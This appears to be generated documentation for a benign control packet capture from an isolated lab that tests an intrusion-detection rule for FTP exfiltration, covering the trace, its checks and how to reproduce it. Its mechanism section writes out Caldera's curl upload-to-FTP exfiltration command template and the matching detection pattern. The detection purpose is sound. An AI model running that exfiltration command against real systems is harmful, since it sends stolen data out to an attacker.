# benign.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T20:41:00Z; regenerate with: cyberlab doc <lab> benign.pcap -->

Ordinary use: LIST, RETR, two STOR of normal names; rule 340 stays silent.

| | |
|---|---|
| Mission | FTP exfiltration of a compressed archive as Caldera's stockpile ability d754878c does it, plus ordinary FTP uploads as benign |
| Standards | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) |
| Lab | `mmt-g2-340-ftp-exfil` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:40:59Z |
| Frames | 134 (ether, pcap) |
| Duration | 1.298152 second (first packet 2026-12-05 20:40:54.234431 UTC) |
| Size | 25315 bytes |
| SHA-256 | `e7a57aa7ed624c7ad57f86e82ddacd7a66632cd47336586c39c724a7f39af5bd` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Client `172.28.0.2`** (lab service `generator`, built from `generator-image/`) talks to **Server `172.28.0.1`** (lab service `victim`, built from `victim-image/`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Client<br/>172.28.0.2<br/>service generator<br/>built from generator-image/"]
    n1["Server<br/>172.28.0.1<br/>service victim<br/>built from victim-image/"]
  end
  n0 -- "70 frames" --> n1
  n1 -- "64 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Client | `172.28.0.2` | `c2:6f:04:3b:01:45` | `generator` (built from `generator-image/`) | 70 | 64 | Docker, while the lab ran |
| Server | `172.28.0.1` | `d2:8f:39:70:a7:62` | `victim` (built from `victim-image/`) | 64 | 70 | Docker, while the lab ran |

_The lab's `generator` service is the client and its `victim` service the server: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) | Exfiltration Over Unencrypted Non-C2 Protocol (attack.mitre.org, fetched 2026-12-05) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** mitre/stockpile data/abilities/exfiltration/d754878c-17dd-46dc-891c-a993f8a10336.yml, linux sh command → run verbatim with curl

## What it contains

- **Protocol:** FTP over TCP 21 (passive data 30000-30010)
- **Made for:** mmt-rule-generator (issue #91 batch 2, writer mmt-G2): test_rule.sh --attack/--benign for rule 340, probe_attrs.sh on ftp.packet_request, ftp.packet_request_parameter
- **Mission scope:** FTP upload exfiltration (Caldera stockpile "Exfil Compressed Archive to FTP Server") against ProFTPD, for an mmt-security rule
- **Requested:** 2026-12-05: issue #91 batch 2, rule 340 → attack.pcap, benign.pcap

### Exchange

30 of 134 frames, in order (TCP SYN/ACK, FIN and ACK segments without payload left out), from `tshark -n`: dashed arrows are sent by the server, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Client<br/>172.28.0.2
  participant p1 as Server<br/>172.28.0.1
  p0->>p1: [1] 0.000 s TCP 53884 → 21 [SYN]
  p1-->>p0: [4] 0.001 s FTP Response: 220 ProFTPD Server (lab ftp) [172.28.0.1]
  p0->>p1: [6] 0.001 s FTP Request: USER caldera
  p1-->>p0: [8] 0.001 s FTP Response: 331 Password required for caldera
  p0->>p1: [9] 0.001 s FTP Request: PASS exfilpass
  p1-->>p0: [10] 0.024 s FTP Response: 230 User caldera logged in
  p0->>p1: [11] 0.024 s FTP Request: PWD
  p1-->>p0: [12] 0.024 s FTP Response: 257 #quot;/#quot; is the current directory
  p0->>p1: [13] 0.024 s FTP Request: EPSV
  p1-->>p0: [14] 0.024 s FTP Response: 229 Entering Extended Passive Mode (#124;#124;#124;300…
  p0->>p1: [15] 0.024 s TCP 46552 → 30007 [SYN]
  p0->>p1: [18] 0.024 s FTP Request: TYPE A
  p1-->>p0: [19] 0.024 s FTP Response: 200 Type set to A
  p0->>p1: [20] 0.024 s FTP Request: LIST
  p1-->>p0: [21] 0.024 s FTP Response: 150 Opening ASCII mode data connection for…
  p1-->>p0: [22] 0.024 s FTP-DATA FTP Data: 67 bytes (EPASV) (TYPE A)
  p1-->>p0: [25] 0.024 s FTP Response: 226 Transfer complete
  p0->>p1: [27] 0.024 s FTP Request: QUIT
  p1-->>p0: [28] 0.024 s FTP Response: 221 Goodbye.
  p0->>p1: [32] 0.029 s TCP 53890 → 21 [SYN]
  p1-->>p0: [35] 0.426 s FTP Response: 220 ProFTPD Server (lab ftp) [172.28.0.1]
  p0->>p1: [37] 0.426 s FTP Request: USER caldera
  p1-->>p0: [39] 0.426 s FTP Response: 331 Password required for caldera
  p0->>p1: [40] 0.426 s FTP Request: PASS exfilpass
  p1-->>p0: [41] 0.448 s FTP Response: 230 User caldera logged in
  p0->>p1: [42] 0.448 s FTP Request: PWD
  p1-->>p0: [43] 0.448 s FTP Response: 257 #quot;/#quot; is the current directory
  p0->>p1: [44] 0.448 s FTP Request: EPSV
  p1-->>p0: [45] 0.448 s FTP Response: 229 Entering Extended Passive Mode (#124;#124;#124;300…
  p0->>p1: [46] 0.448 s TCP 52232 → 30002 [SYN]
  Note over p0,p1: 104 more frame(s) not drawn, 55 of them TCP SYN/ACK, FIN and ACK segments without payload
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 0.05 s, all directions"
  x-axis "seconds since the first frame" ["0", "0.05", "0.1", "0.15", "0.2", "0.25", "0.3", "0.35", "0.4", "0.45", "0.5", "0.55", "0.6", "0.65", "0.7", "0.75", "0.8", "0.85", "0.9", "0.95", "1", "1.05", "1.1", "1.15", "1.2", "1.25"]
  y-axis "frames"
  bar [34, 0, 0, 0, 0, 0, 0, 0, 32, 3, 0, 0, 0, 0, 0, 0, 0, 33, 0, 0, 0, 0, 0, 0, 0, 32]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "FTP" : 66
  "TCP" : 63
  "FTP-DATA" : 5
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:134 bytes:23147
  ip                                     frames:134 bytes:23147
    tcp                                  frames:134 bytes:23147
      ftp                                frames:66 bytes:5905
        ftp.current-working-directory    frames:66 bytes:5905
      ftp-data                           frames:5 bytes:12956
        ftp-data.setup-frame             frames:5 bytes:12956
          ftp-data.setup-method          frames:5 bytes:12956
            ftp-data.command             frames:5 bytes:12956
(deeper layers omitted)
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.28.0.2           <-> 172.28.0.1                64 5609 bytes      70 17 kB         134 23 kB         0.000000000         1.2982
```

Packets (first 40 of 134) (`tshark -n -r benign.pcap`):

```text
    1   0.000000   172.28.0.2 → 172.28.0.1   TCP 74 53884 → 21 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=706431717 TSecr=0 WS=1024
    2   0.000026   172.28.0.1 → 172.28.0.2   TCP 74 21 → 53884 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4290581381 TSecr=706431717 WS=1024
    3   0.000044   172.28.0.2 → 172.28.0.1   TCP 66 53884 → 21 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=706431717 TSecr=4290581381
    4   0.000798   172.28.0.1 → 172.28.0.2   FTP 109 Response: 220 ProFTPD Server (lab ftp) [172.28.0.1]
    5   0.000817   172.28.0.2 → 172.28.0.1   TCP 66 53884 → 21 [ACK] Seq=1 Ack=44 Win=64512 Len=0 TSval=706431718 TSecr=4290581382
    6   0.000864   172.28.0.2 → 172.28.0.1   FTP 80 Request: USER caldera
    7   0.000879   172.28.0.1 → 172.28.0.2   TCP 66 21 → 53884 [ACK] Seq=44 Ack=15 Win=65536 Len=0 TSval=4290581382 TSecr=706431718
    8   0.000927   172.28.0.1 → 172.28.0.2   FTP 101 Response: 331 Password required for caldera
    9   0.000956   172.28.0.2 → 172.28.0.1   FTP 82 Request: PASS exfilpass
   10   0.023579   172.28.0.1 → 172.28.0.2   FTP 94 Response: 230 User caldera logged in
   11   0.023745   172.28.0.2 → 172.28.0.1   FTP 71 Request: PWD
   12   0.023789   172.28.0.1 → 172.28.0.2   FTP 100 Response: 257 "/" is the current directory
   13   0.023805   172.28.0.2 → 172.28.0.1   FTP 72 Request: EPSV
   14   0.023857   172.28.0.1 → 172.28.0.2   FTP 114 Response: 229 Entering Extended Passive Mode (|||30007|)
   15   0.023915   172.28.0.2 → 172.28.0.1   TCP 74 46552 → 30007 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=706431741 TSecr=0 WS=1024
   16   0.023925   172.28.0.1 → 172.28.0.2   TCP 74 30007 → 46552 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4290581405 TSecr=706431741 WS=1024
   17   0.023932   172.28.0.2 → 172.28.0.1   TCP 66 46552 → 30007 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=706431741 TSecr=4290581405
   18   0.023947   172.28.0.2 → 172.28.0.1   FTP 74 Request: TYPE A
   19   0.023962   172.28.0.1 → 172.28.0.2   FTP 85 Response: 200 Type set to A
   20   0.023972   172.28.0.2 → 172.28.0.1   FTP 72 Request: LIST
   21   0.024016   172.28.0.1 → 172.28.0.2   FTP 120 Response: 150 Opening ASCII mode data connection for file list
   22   0.024083   172.28.0.1 → 172.28.0.2   FTP-DATA 133 FTP Data: 67 bytes (EPASV) (TYPE A)
   23   0.024104   172.28.0.2 → 172.28.0.1   TCP 66 46552 → 30007 [FIN, ACK] Seq=1 Ack=69 Win=64512 Len=0 TSval=706431742 TSecr=4290581405
   24   0.024108   172.28.0.1 → 172.28.0.2   TCP 66 30007 → 46552 [ACK] Seq=69 Ack=2 Win=65536 Len=0 TSval=4290581406 TSecr=706431742
   25   0.024125   172.28.0.1 → 172.28.0.2   FTP 89 Response: 226 Transfer complete
   26   0.024132   172.28.0.2 → 172.28.0.1   TCP 66 53884 → 21 [ACK] Seq=56 Ack=285 Win=64512 Len=0 TSval=706431742 TSecr=4290581405
   27   0.024182   172.28.0.2 → 172.28.0.1   FTP 72 Request: QUIT
   28   0.024195   172.28.0.1 → 172.28.0.2   FTP 80 Response: 221 Goodbye.
   29   0.024203   172.28.0.2 → 172.28.0.1   TCP 66 53884 → 21 [FIN, ACK] Seq=62 Ack=299 Win=64512 Len=0 TSval=706431742 TSecr=4290581406
   30   0.024212   172.28.0.1 → 172.28.0.2   TCP 66 21 → 53884 [FIN, ACK] Seq=299 Ack=63 Win=65536 Len=0 TSval=4290581406 TSecr=706431742
   31   0.024220   172.28.0.2 → 172.28.0.1   TCP 66 53884 → 21 [ACK] Seq=63 Ack=300 Win=64512 Len=0 TSval=706431742 TSecr=4290581406
   32   0.028528   172.28.0.2 → 172.28.0.1   TCP 74 53890 → 21 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=706431746 TSecr=0 WS=1024
   33   0.028547   172.28.0.1 → 172.28.0.2   TCP 74 21 → 53890 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=4290581410 TSecr=706431746 WS=1024
   34   0.028556   172.28.0.2 → 172.28.0.1   TCP 66 53890 → 21 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=706431746 TSecr=4290581410
   35   0.425978   172.28.0.1 → 172.28.0.2   FTP 109 Response: 220 ProFTPD Server (lab ftp) [172.28.0.1]
   36   0.426023   172.28.0.2 → 172.28.0.1   TCP 66 53890 → 21 [ACK] Seq=1 Ack=44 Win=64512 Len=0 TSval=706432143 TSecr=4290581807
   37   0.426064   172.28.0.2 → 172.28.0.1   FTP 80 Request: USER caldera
   38   0.426072   172.28.0.1 → 172.28.0.2   TCP 66 21 → 53890 [ACK] Seq=44 Ack=15 Win=65536 Len=0 TSval=4290581807 TSecr=706432143
   39   0.426196   172.28.0.1 → 172.28.0.2   FTP 101 Response: 331 Password required for caldera
   40   0.426222   172.28.0.2 → 172.28.0.1   FTP 82 Request: PASS exfilpass
… 94 more
```

</details>

## Mechanism: Caldera "Exfil Compressed Archive to FTP Server" (T1048.003)

**Who is who:** the attacker is the lab's `generator` service, a Caldera agent stand-in that runs the ability's shell command (curl); the victim is the `victim` service, an FTP server (ProFTPD) standing in for the adversary's drop server. Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant A as Agent host (curl)
  participant F as FTP server (ProFTPD, TCP 21)
  A->>F: USER caldera / PASS
  F-->>A: 230 logged in
  A->>F: EPSV
  F-->>A: 229 passive port
  A->>F: STOR 20261205HHMMSS-exfil-<paw>-staged.tar.gz
  A->>F: archive bytes on the data connection
  F-->>A: 226 Transfer complete
```

Caldera's Advanced Thief adversaries stage files, compress them, then run this ability. Its linux command is `curl -T <archive> ftp://<server>/$RemoteName` where RemoteName is `$(date '+%Y%m%d%H%M%S')-exfil-<paw>-<basename>`; the Windows command uploads the same name with FtpWebRequest. A detector keys on the FTP STOR command whose argument holds `-exfil-` after a 14-digit timestamp.

### In this trace

```mermaid
sequenceDiagram
  participant C as generator (curl)
  participant F as victim (ProFTPD)
  C->>F: LIST, RETR readme.txt
  C->>F: STOR notes-2026-12.txt, STOR backup-20261205.tar.gz
  F-->>C: 226 each
```

### References

- [T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol](https://attack.mitre.org/techniques/T1048/003/)
- [Caldera stockpile ability d754878c](https://github.com/mitre/stockpile/blob/master/data/abilities/exfiltration/d754878c-17dd-46dc-891c-a993f8a10336.yml)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "ftp", "min": 1, "endpoints": 2},
  {"filter": "ftp.request.command == \"STOR\"", "min": 2, "claim": "normal uploads present"},
  {"filter": "ftp.request.command == \"STOR\" && ftp.request.arg contains \"-exfil-\"", "max": 0, "claim": "no Caldera remote name"}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 134 frames (1..10000)
- PASS 'ftp' matches 66 frame(s), expected 1..∞; 2 distinct source(s), expected >= 2
- PASS 'ftp.request.command == "STOR"' matches 2 frame(s), expected 2..∞ [claim: normal uploads present]
- PASS 'ftp.request.command == "STOR" && ftp.request.arg contains "-exfil-"' matches 0 frame(s), expected 0..0 [claim: no Caldera remote name]

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode benign"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/benign.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 5 checks, PASS"]
  s6["out/benign.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — real curl and a real FTP server
- **Server/client:** ProFTPD (debian 12 package) built from debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e; curl (debian 12 package) on the same base
- **Command:** `cyberlab run <lab> benign`
- **Environment:** `MODE=benign`, `PCAP=benign`, `CYBERLAB_TIMEOUT=600`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/benign.pcap tcp` (network of `service:victim`) |
| generator | built from `generator-image/Dockerfile` | `sh /lab/gen.sh victim benign` |
| victim | built from `victim-image/Dockerfile` | the image's default command |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `cyberlab-mmt-g2-340-ftp-exfil-victim:latest` | `sha256:579f412f7669` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `cyberlab-mmt-g2-340-ftp-exfil-generator:latest` | `sha256:7fcf8500ed0d` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| base `debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e` | `sha256:c59f6dfd2656` | `debian@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e` | linux/arm64/v8 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `9d239a1cb944fb05…` | same |
| [`gen.sh`](../gen.sh) | `b3f61758b4caea7f…` | same |
| [`generator-image/Dockerfile`](../generator-image/Dockerfile) | `e640f4ddbb4d21d9…` | same |
| [`victim-image/Dockerfile`](../victim-image/Dockerfile) | `f269f4477cab2b23…` | same |
| [`victim-image/proftpd.conf`](../victim-image/proftpd.conf) | `30ff54ee6b3ecdd3…` | same |

Generator output (last 12 lines of [`benign.generator.log`](benign.generator.log)):

```text
-rw-r--r--   1 0        0              18 Dec  5 20:40 readme.txt
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed

  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0
100    14    0     0  100    14      0     33 --:--:-- --:--:-- --:--:--    33
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed

  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0
  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0
100 12527    0     0  100 12527      0  29805 --:--:-- --:--:-- --:--:-- 29755
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`mmt-g2-340-ftp-exfil`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> benign` with the copy as `<lab-dir>`. It regenerates `out/benign.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
